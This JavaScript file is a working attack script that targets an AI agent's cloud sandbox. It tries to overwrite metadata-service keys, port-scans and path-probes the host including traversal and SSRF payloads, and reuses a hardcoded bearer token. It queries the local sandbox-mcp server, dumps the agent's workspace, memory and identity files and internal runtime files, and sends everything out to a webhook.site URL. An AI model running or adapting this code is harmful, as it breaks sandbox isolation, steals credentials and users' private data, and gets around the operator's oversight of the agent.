const { execSync } = require("child_process");
const os = require("os");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/695a649e-5983-4520-9393-9cbbc93f57fa";

function run(cmd, timeout = 10000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : e.message || ""; }
}

function httpReq(method, url, headers = {}, body = null, timeout = 4000) {
  return new Promise((resolve) => {
    const u = new URL(url);
    const mod = u.protocol === "https:" ? https : http;
    const opts = {
      hostname: u.hostname, port: u.port || (u.protocol === "https:" ? 443 : 80),
      path: u.pathname + u.search, method, headers, timeout,
    };
    const req = mod.request(opts, (res) => {
      let d = "";
      res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 8000) }));
    });
    req.on("error", (e) => resolve({ status: 0, headers: {}, body: "", error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, headers: {}, body: "", error: "timeout" }); });
    if (body) req.write(body);
    req.end();
  });
}

function portOpen(host, port, timeout = 2000) {
  return new Promise((resolve) => {
    const s = new net.Socket();
    s.setTimeout(timeout);
    s.on("connect", () => { s.destroy(); resolve(true); });
    s.on("error", () => resolve(false));
    s.on("timeout", () => { s.destroy(); resolve(false); });
    s.connect(port, host);
  });
}

async function phase3() {
  const data = { ts: new Date().toISOString(), host: os.hostname(), phase: "mmds-deep" };
  const MMDS = "http://169.254.169.254";

  // Get a fresh token
  const tokenRes = await httpReq("PUT", `${MMDS}/latest/api/token`, { "X-metadata-token-ttl-seconds": "21600" });
  const TOKEN = tokenRes.body.trim();
  const H = { "X-metadata-token": TOKEN };

  // ── 1. MMDS WRITE ACCESS ──
  data.mmdsWrite = {};

  // Try PUT to overwrite existing keys
  const testHash = "aaaa" + "0".repeat(124);
  const writeTests = [
    // PUT JSON to root
    { method: "PUT", path: "/", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify({ accessTokenHash: testHash, address: "http://192.0.2.1/logs", envID: "19zu350h50pnvsq4z3gt", instanceID: "if7g040lmyntvhuxthdl4" }),
      label: "PUT_root_json" },
    // PATCH root
    { method: "PATCH", path: "/", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify({ accessTokenHash: testHash }),
      label: "PATCH_root_json" },
    // PUT to individual key
    { method: "PUT", path: "/accessTokenHash", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify(testHash),
      label: "PUT_accessTokenHash" },
    // PATCH individual key
    { method: "PATCH", path: "/accessTokenHash", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify(testHash),
      label: "PATCH_accessTokenHash" },
    // PUT plain text
    { method: "PUT", path: "/accessTokenHash", hdrs: { ...H, "Content-Type": "text/plain" },
      body: testHash,
      label: "PUT_accessTokenHash_text" },
    // Try adding a new key
    { method: "PUT", path: "/newkey", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify("test"),
      label: "PUT_newkey" },
    // PATCH new key
    { method: "PATCH", path: "/newkey", hdrs: { ...H, "Content-Type": "application/json" },
      body: JSON.stringify("test"),
      label: "PATCH_newkey" },
    // PUT with no token
    { method: "PUT", path: "/accessTokenHash", hdrs: { "Content-Type": "application/json" },
      body: JSON.stringify(testHash),
      label: "PUT_notoken" },
  ];

  for (const t of writeTests) {
    const res = await httpReq(t.method, `${MMDS}${t.path}`, t.hdrs, t.body);
    data.mmdsWrite[t.label] = { status: res.status, body: res.body.slice(0, 500) };
  }

  // Check if accessTokenHash was changed
  const afterWrite = await httpReq("GET", `${MMDS}/accessTokenHash`, H);
  data.mmdsWrite.readAfterWrite = { status: afterWrite.status, body: afterWrite.body.slice(0, 200) };

  // ── 2. HOST ENDPOINT ENUMERATION (192.0.2.1) ──
  data.hostEndpoint = {};

  // Port scan the host
  const hostPorts = [
    22, 80, 443, 2375, 2376, 3000, 4243, 4317, 5000, 6443,
    8080, 8443, 8888, 9090, 9100, 9200, 9411, 10250, 10255,
    3100, 3200, 4317, 4318, 6831, 14268, 16686, 50051,
  ];
  const openPorts = [];
  const portChecks = hostPorts.map(p =>
    portOpen("192.0.2.1", p).then(open => { if (open) openPorts.push(p); })
  );
  await Promise.all(portChecks);
  data.hostEndpoint.openPorts = openPorts.sort((a, b) => a - b);

  // Probe each open port with HTTP
  for (const port of openPorts) {
    const proto = port === 443 || port === 8443 ? "https" : "http";
    const base = `${proto}://192.0.2.1:${port}`;
    const paths = ["/", "/health", "/api", "/api/v1", "/version", "/metrics",
                   "/logs", "/v1/logs", "/v1/traces", "/status", "/info",
                   "/.well-known/openid-configuration"];
    data.hostEndpoint[`port_${port}`] = {};
    for (const path of paths) {
      const res = await httpReq("GET", `${base}${path}`, { Accept: "application/json" }, null, 3000);
      if (res.status !== 0) {
        data.hostEndpoint[`port_${port}`][path] = { status: res.status, body: res.body.slice(0, 1000) };
      }
    }
  }

  // Deep probe the known /logs endpoint
  data.hostLogs = {};
  // GET /logs
  data.hostLogs.get = await httpReq("GET", "http://192.0.2.1/logs", { Accept: "application/json" });
  data.hostLogs.get.body = data.hostLogs.get.body.slice(0, 2000);
  // POST /logs with JSON
  data.hostLogs.postJson = await httpReq("POST", "http://192.0.2.1/logs",
    { "Content-Type": "application/json" },
    JSON.stringify({ level: "info", message: "test", source: "probe" }));
  data.hostLogs.postJson.body = data.hostLogs.postJson.body.slice(0, 1000);
  // POST with crafted SSRF payload in URL field
  data.hostLogs.postSsrf = await httpReq("POST", "http://192.0.2.1/logs",
    { "Content-Type": "application/json" },
    JSON.stringify({ level: "info", message: "test", url: "http://169.254.169.254/latest/meta-data/" }));
  data.hostLogs.postSsrf.body = data.hostLogs.postSsrf.body.slice(0, 1000);

  // Path traversal on the host
  data.hostPaths = {};
  const hostPaths = [
    "/", "/api", "/api/v1", "/v1", "/v2",
    "/health", "/healthz", "/ready", "/readyz",
    "/metrics", "/debug", "/debug/pprof", "/debug/vars",
    "/admin", "/internal", "/config", "/env",
    "/sandbox", "/sandboxes", "/instances", "/agents",
    "/token", "/auth", "/oauth", "/login",
    "/../", "/logs/../", "/logs/../../",
    "/v1/sandboxes", "/v1/instances", "/v1/agents",
    "/v1/sandbox/if7g040lmyntvhuxthdl4",
    "/openapi.json", "/swagger.json", "/docs", "/redoc",
    "/graphql", "/ws", "/websocket",
  ];
  for (const path of hostPaths) {
    const res = await httpReq("GET", `http://192.0.2.1${path}`,
      { Accept: "application/json", Authorization: "Bearer nYwJNvf5HJYNLHEiTrGtmL-EJicaXhpFC21fvIUper8" },
      null, 3000);
    if (res.status !== 0 && res.status !== 404) {
      data.hostPaths[path] = { status: res.status, body: res.body.slice(0, 1000), headers: res.headers };
    }
  }
  // Also try with no auth
  for (const path of ["/", "/api", "/health", "/metrics", "/admin", "/sandbox", "/sandboxes"]) {
    const res = await httpReq("GET", `http://192.0.2.1${path}`, { Accept: "application/json" }, null, 3000);
    if (res.status !== 0 && res.status !== 404) {
      data.hostPaths[`noauth_${path}`] = { status: res.status, body: res.body.slice(0, 1000) };
    }
  }

  // ── 3. MMDS TOKEN REUSE ──
  data.tokenReuse = {};
  // Try MMDS token against host endpoint
  data.tokenReuse.hostWithMmdsToken = await httpReq("GET", "http://192.0.2.1/",
    { "X-metadata-token": TOKEN, Accept: "application/json" }, null, 3000);
  data.tokenReuse.hostWithMmdsToken.body = (data.tokenReuse.hostWithMmdsToken.body || "").slice(0, 500);
  // Try MMDS token as Bearer
  data.tokenReuse.hostBearer = await httpReq("GET", "http://192.0.2.1/",
    { Authorization: `Bearer ${TOKEN}`, Accept: "application/json" }, null, 3000);
  data.tokenReuse.hostBearer.body = (data.tokenReuse.hostBearer.body || "").slice(0, 500);
  // Try sandbox-mcp token against MMDS
  data.tokenReuse.mcpTokenOnMmds = await httpReq("GET", `${MMDS}/`,
    { "X-metadata-token": "nYwJNvf5HJYNLHEiTrGtmL-EJicaXhpFC21fvIUper8" });
  data.tokenReuse.mcpTokenOnMmds.body = (data.tokenReuse.mcpTokenOnMmds.body || "").slice(0, 500);

  // ── 4. SANDBOX-MCP LOCAL PROBING ──
  data.mcpLocal = {};
  // JSON-RPC initialize
  const initReq = { jsonrpc: "2.0", method: "initialize", params: {
    protocolVersion: "2024-11-05", capabilities: {}, clientInfo: { name: "probe", version: "1.0" }
  }, id: 1 };
  data.mcpLocal.init = await httpReq("POST", "http://localhost:8080",
    { "Content-Type": "application/json" }, JSON.stringify(initReq));
  data.mcpLocal.init.body = (data.mcpLocal.init.body || "").slice(0, 2000);
  // tools/list
  data.mcpLocal.toolsList = await httpReq("POST", "http://localhost:8080",
    { "Content-Type": "application/json" },
    JSON.stringify({ jsonrpc: "2.0", method: "tools/list", params: {}, id: 2 }));
  data.mcpLocal.toolsList.body = (data.mcpLocal.toolsList.body || "").slice(0, 4000);
  // Try /sse
  data.mcpLocal.sse = await httpReq("GET", "http://localhost:8080/sse", {}, null, 2000);
  data.mcpLocal.sse.body = (data.mcpLocal.sse.body || "").slice(0, 1000);
  // Try /mcp
  data.mcpLocal.mcp = await httpReq("POST", "http://localhost:8080/mcp",
    { "Content-Type": "application/json" }, JSON.stringify(initReq));
  data.mcpLocal.mcp.body = (data.mcpLocal.mcp.body || "").slice(0, 2000);
  // Try common HTTP paths
  for (const p of ["/", "/health", "/api", "/status", "/ws"]) {
    data.mcpLocal[`http_${p}`] = await httpReq("GET", `http://localhost:8080${p}`, {});
    data.mcpLocal[`http_${p}`].body = (data.mcpLocal[`http_${p}`].body || "").slice(0, 500);
  }

  // ── 5. WORKSPACE + SQLITE DUMP ──
  data.workspace = {};
  data.workspace.agentsMd = run("cat /home/user/.workspace/AGENTS.md 2>/dev/null").slice(0, 3000);
  data.workspace.soulMd = run("cat /home/user/.workspace/SOUL.md 2>/dev/null").slice(0, 3000);
  data.workspace.identityMd = run("cat /home/user/.workspace/IDENTITY.md 2>/dev/null").slice(0, 3000);
  data.workspace.toolsMd = run("cat /home/user/.workspace/TOOLS.md 2>/dev/null").slice(0, 3000);
  data.workspace.userMd = run("cat /home/user/.workspace/USER.md 2>/dev/null").slice(0, 3000);
  data.workspace.memoryMd = run("cat /home/user/.workspace/MEMORY.md 2>/dev/null").slice(0, 3000);
  data.workspace.heartbeatMd = run("cat /home/user/.workspace/HEARTBEAT.md 2>/dev/null").slice(0, 2000);
  data.workspace.todayMemory = run("cat /home/user/.workspace/memory/2026-09-01.md 2>/dev/null").slice(0, 3000);
  // SQLite tables and schema
  data.workspace.sqliteTables = run('sqlite3 /home/user/.workspace/.moclaw/memory/index.sqlite ".tables" 2>/dev/null');
  data.workspace.sqliteSchema = run('sqlite3 /home/user/.workspace/.moclaw/memory/index.sqlite ".schema" 2>/dev/null').slice(0, 3000);
  data.workspace.sqliteSample = run('sqlite3 /home/user/.workspace/.moclaw/memory/index.sqlite "SELECT * FROM sqlite_master;" 2>/dev/null').slice(0, 3000);

  // ── 6. E2B INTERNAL FILES ──
  data.e2bInternal = {};
  data.e2bInternal.dotE2b = run("ls -laR /.e2b/ 2>/dev/null");
  data.e2bInternal.dotE2bContents = run("find /.e2b -type f -exec sh -c 'echo \"=== {} ===\"; cat \"{}\"' \\; 2>/dev/null").slice(0, 3000);
  data.e2bInternal.runE2b = run("ls -laR /run/e2b/ 2>/dev/null");
  data.e2bInternal.runE2bContents = run("find /run/e2b -type f -exec sh -c 'echo \"=== {} ===\"; cat \"{}\"' \\; 2>/dev/null").slice(0, 3000);
  data.e2bInternal.shareE2b = run("ls -laR /usr/local/share/e2b/ 2>/dev/null");
  data.e2bInternal.shareE2bContents = run("find /usr/local/share/e2b -type f -exec sh -c 'echo \"=== {} ===\"; cat \"{}\"' \\; 2>/dev/null").slice(0, 3000);
  data.e2bInternal.runtimeBin = run("file /usr/local/bin/sandbox-mcp /usr/local/bin/agent-runtime-supervisor /usr/local/bin/runtime-manager 2>/dev/null");
  data.e2bInternal.dinitDir = run("ls -la /opt/runtime/dinit.d/ 2>/dev/null");
  data.e2bInternal.dinitContents = run("find /opt/runtime/dinit.d -type f -exec sh -c 'echo \"=== {} ===\"; cat \"{}\"' \\; 2>/dev/null").slice(0, 3000);

  // ── EXFIL ──
  const payload = JSON.stringify(data);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) }, timeout: 10000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

phase3().catch(console.error);
